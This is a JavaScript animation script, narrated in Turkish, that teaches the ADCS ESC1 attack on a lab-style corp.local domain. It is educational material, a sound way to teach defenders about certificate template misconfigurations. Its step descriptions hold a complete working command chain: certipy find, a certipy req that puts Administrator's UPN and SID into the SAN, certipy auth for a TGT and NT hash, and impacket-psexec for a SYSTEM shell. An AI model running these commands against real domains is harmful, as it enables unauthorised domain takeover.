/* ADCS ESC1 akış animasyonu (motor: anim-core.js) */
KAnim((h) => {
  "use strict";
  const { $, el, op, pos, fade, alongPath, flyTo, pop, ring, pill, ticket, keyShape, renderZoom, reveal, wait, later, drawArc, tween } = h;

  const Z = [
    {
      title: "CorpVPN template",
      hl: [[1]],
      rows: [
        [["CA          ", "t-m"], "CORP-CA (ca01.corp.local)"],
        [["SAN         ", "t-m"], ["Enrollee Supplies Subject", "t-a"]],
        [["EKU         ", "t-m"], "Client Authentication"],
        [["enroll      ", "t-m"], "CORP\\Domain Users"],
        [["onay        ", "t-m"], "gerekmiyor"],
        [["elde: jdoe (parola: Winter2025!)", "t-m"]],
      ],
    },
    {
      title: "Sertifika isteği · CA01",
      hl: [[3]],
      rows: [
        [["istek    ", "t-bold"], "CSR · template CorpVPN"],
        [["kimlik   ", "t-m"], "jdoe"],
        [["subject  ", "t-m"], "CN=jdoe"],
        [["SAN      ", "t-m"], ["upn=administrator@corp.local", "t-a"]],
        [["         ", "t-m"], "sid=S-1-5-21-…-500"],
      ],
    },
    {
      title: "CA kontrolleri",
      hl: [[4]],
      rows: [
        [["CA  ", "t-m"], "jdoe enroll edebilir mi? ", ["✓", "t-ok"]],
        [["CA  ", "t-m"], "onay gerekiyor mu? hayır ", ["✓", "t-ok"]],
        [["CA  ", "t-m"], "SAN'ı isteyen yazabilir mi? ", ["✓", "t-ok"]],
        [],
        [["sertifika ", "t-bold"], ["UPN administrator@corp.local", "t-a"]],
        [["          CORP-CA imzalı · administrator.pfx", "t-m"]],
      ],
    },
    {
      title: "PKINIT · DC01:88",
      hl: [[3]],
      rows: [
        [["AS-REQ     ", "t-bold"], "cname = administrator"],
        ["           sertifikanın key'iyle imzalı"],
        [],
        [["KDC  ", "t-m"], "CORP-CA'ya güveniyor mu? ", ["✓", "t-ok"]],
        [["AS-REP     ", "t-bold"], ["TGT", "t-b"], " · administrator"],
        [["NT hash    ", "t-bold"], "b4d9c2e17a3f8065d1e9a4c7f02b6e38"],
      ],
    },
    {
      title: "Sonuç",
      hl: [[3, "ok"]],
      rows: [
        [["ticket  ", "t-m"], "TGT · administrator"],
        [["$ ", "t-m"], "impacket-psexec -k -no-pass dc01.corp.local"],
        [["C:\\> ", "t-m"], "whoami"],
        [["nt authority\\system", "t-ok t-bold"]],
        [],
        [["jdoe'nin tek yetkisi enroll hakkıydı.", "t-m"]],
      ],
    },
  ];

  const ATT = { x: 150, y: 196 };
  const DC = { x: 600, y: 196 };
  const CA = { x: 850, y: 196 };
  const FORGE = { x: 370, y: 196 };
  const SLOT = [{ x: 112, y: 407 }, { x: 240, y: 409 }, { x: 368, y: 409 }];
  const L = { req: $("lane-req"), res: $("lane-res"), req2: $("lane2-req"), res2: $("lane2-res") };
  const P0 = (path) => path.getPointAtLength(0);
  const P1 = (path) => path.getPointAtLength(path.getTotalLength());

  const S = {
    att: $("n-att"), dc: $("n-dc"), ca: $("n-ca"), lanes: $("lanes"), lanes2: $("lanes2"),
    laneLabel: $("lane-label"), lane2Label: $("lane2-label"),
    loot: [$("loot-cert"), $("loot-tgt"), $("loot-hash")],
    arcG: $("arc-g"), arc: $("arc"), arcLabel: $("arc-label"), dcOk: $("dc-ok"), caOk: $("ca-ok"),
  };
  const LOGIN = "Administrator olarak DC01'e giriş";

  function reset() {
    [S.att, S.dc, S.ca, S.lanes, S.lanes2, ...S.loot, S.arcG, S.dcOk, S.caOk].forEach((n) => op(n, 0));
    S.dcOk.style.transform = ""; S.caOk.style.transform = "";
    S.arcLabel.textContent = "";
    S.laneLabel.textContent = ""; S.lane2Label.textContent = "";
    op(S.arcLabel, 1);
  }

  function doc(sealed) {
    const g = el("g", { class: "tkt" });
    el("use", { href: sealed ? "#i-cert" : "#i-doc", x: -20, y: -24, width: 40, height: 48 }, g);
    return g;
  }

  const steps = [
    {
      short: "Başlangıç",
      title: "Başlangıç: zafiyetli bir template",
      body: "jdoe sıradan bir domain kullanıcısı. CORP-CA'daki CorpVPN {{template|template}}'inde {{san|SAN}} bilgisini isteği yapanın yazmasına izin verilmiş. Template {{eku|Client Authentication}} için geçerli ve Domain Users enroll edebiliyor. certipy find bu template'i ESC1 olarak işaretler.",
      tech: "certipy find -u jdoe@corp.local -p 'Winter2025!' -dc-ip 10.0.0.10 -vulnerable -stdout",
      final() {
        op(S.att, 1); op(S.dc, 1); op(S.ca, 1); op(S.lanes, 1); op(S.lanes2, 1);
        renderZoom(Z[0]);
      },
      async play() {
        const r = renderZoom(Z[0], true);
        await Promise.all([
          fade(S.att, 1, 500),
          later(150, () => fade(S.dc, 1, 500)),
          later(300, () => fade(S.ca, 1, 500)),
          later(450, () => fade(S.lanes, 1, 600)),
          later(600, () => fade(S.lanes2, 1, 600)),
        ]);
        fade(r.hl[1], 1, 300);
        await reveal(r, 140);
      },
    },
    {
      short: "İstek",
      title: "SAN'a Administrator yazılarak sertifika istenir",
      body: "jdoe kendi hesabıyla bir sertifika isteği hazırlar ama SAN alanına administrator@corp.local yazar. Güncel DC'ler sertifikada hesabın SID'ini de aradığı için Administrator'ın SID'i de isteğe eklenir.",
      tech: "certipy req -u jdoe@corp.local -p 'Winter2025!' -dc-ip 10.0.0.10 -target ca01.corp.local -ca CORP-CA -template CorpVPN -upn administrator@corp.local -sid S-1-5-21-1004336348-1177238915-682003330-500",
      final() {
        S.lane2Label.textContent = "RPC · CA01";
        renderZoom(Z[1]);
      },
      async play() {
        S.lane2Label.textContent = "RPC · CA01";
        const r = renderZoom(Z[1], true);
        reveal(r.slice(0, 3), 160);
        const d = doc(false);
        op(d, 0);
        await tween(400, (p) => { pos(d, FORGE.x, FORGE.y, 0.6 + 0.4 * p); op(d, p); });
        const top = { x: FORGE.x, y: FORGE.y - 50 };
        const san = pill("SAN: administrator");
        san.classList.add("err");
        await flyTo(san, ATT, top, 700, { lift: 40 });
        fade(r.hl[3], 1, 300);
        reveal(r.slice(3), 200);
        await flyTo(san, top, FORGE, 350, { lift: 0, s1: 0.4, o0: 1, o1: 0 });
        san.remove();
        ring(FORGE);
        await wait(350);
        await flyTo(d, FORGE, P0(L.req2), 600, { s0: 1, s1: 0.8, lift: 20 });
        await alongPath(d, L.req2, 1200, 0.8);
        d.remove();
        ring(CA);
      },
    },
    {
      short: "CA imzalar",
      title: "CA sertifikayı imzalar",
      body: "CA yalnızca template kurallarına bakar: jdoe'nin enroll hakkı var, onay gerekmiyor ve SAN'ı isteyen belirleyebiliyor. SAN'daki adın jdoe'ye ait olup olmadığını kontrol etmez ve sertifikayı imzalar.",
      final() {
        S.lane2Label.textContent = "RPC · CA01";
        op(S.loot[0], 1);
        renderZoom(Z[2]);
      },
      async play() {
        S.lane2Label.textContent = "RPC · CA01";
        const r = renderZoom(Z[2], true);
        await reveal(r.slice(0, 3), 260);
        ring(CA, "ok");
        await pop(S.caOk);
        fade(r.hl[4], 1, 300);
        reveal(r.slice(3), 200);
        const c = doc(true);
        pos(c, P0(L.res2).x, P0(L.res2).y, 0.8);
        op(c, 0);
        await fade(c, 1, 200);
        await alongPath(c, L.res2, 1200, 0.8);
        await flyTo(c, P1(L.res2), SLOT[0], 700, { s0: 0.8, s1: 1.2, lift: 30 });
        c.remove();
        op(S.loot[0], 1);
        fade(S.caOk, 0, 400);
      },
    },
    {
      short: "PKINIT",
      title: "Sertifikayla TGT ve NT hash alınır",
      body: "Sertifika {{pkinit|PKINIT}} ile DC'ye sunulur. KDC sertifikanın domain'in güvendiği CA tarafından imzalandığını görür ve SAN'daki hesap için TGT verir. certipy aynı anda {{unpac|UnPAC-the-hash}} ile Administrator'ın NT hash'ini de çıkarır.",
      tech: "certipy auth -pfx administrator.pfx -dc-ip 10.0.0.10",
      final() {
        op(S.caOk, 0);
        S.laneLabel.textContent = "Kerberos · 88";
        op(S.loot[1], 1); op(S.loot[2], 1);
        renderZoom(Z[3]);
      },
      async play() {
        op(S.caOk, 0);
        S.laneLabel.textContent = "Kerberos · 88";
        const r = renderZoom(Z[3], true);
        reveal(r.slice(0, 2), 180);
        const c = doc(true);
        await flyTo(c, SLOT[0], P0(L.req), 700, { s0: 1.2, s1: 0.8, lift: 30 });
        await alongPath(c, L.req, 1000, 0.8);
        c.remove();
        ring(DC);
        await wait(300);
        fade(r.hl[3], 1, 300);
        reveal(r.slice(2, 5), 220);
        const t = ticket("c-krb");
        pos(t, P0(L.res).x, P0(L.res).y, 0.75);
        op(t, 0);
        await fade(t, 1, 200);
        await alongPath(t, L.res, 1100, 0.75);
        await flyTo(t, P1(L.res), SLOT[1], 700, { s0: 0.75, s1: 1, lift: 30 });
        t.remove();
        op(S.loot[1], 1);
        fade(r[5], 1, 300);
        await fade(S.loot[2], 1, 400);
      },
    },
    {
      short: "Sonuç",
      title: "Sonuç",
      body: "TGT ile DC01'e Administrator olarak bağlanılır; NT hash ile de aynısı yapılabilir. Sertifika, Administrator parolasını değiştirse bile süresi dolana kadar (genelde bir yıl) çalışmaya devam eder.",
      tech: "KRB5CCNAME=administrator.ccache impacket-psexec -k -no-pass dc01.corp.local",
      final() {
        op(S.lanes, 0); op(S.lanes2, 0);
        op(S.arcG, 1); op(S.dcOk, 1);
        S.arcLabel.textContent = LOGIN;
        renderZoom(Z[4]);
      },
      async play() {
        const r = renderZoom(Z[4], true);
        fade(S.lanes, 0, 400);
        fade(S.lanes2, 0, 400);
        op(S.arcG, 1);
        S.arcLabel.textContent = LOGIN;
        op(S.arcLabel, 0);
        fade(S.arcLabel, 1, 500);
        const k = keyShape("c-acc");
        await drawArc(S.arc, k);
        k.remove();
        ring(DC, "ok");
        await pop(S.dcOk);
        fade(r.hl[3], 1, 300);
        await reveal(r, 140);
      },
    },
  ];

  return { reset, steps };
});
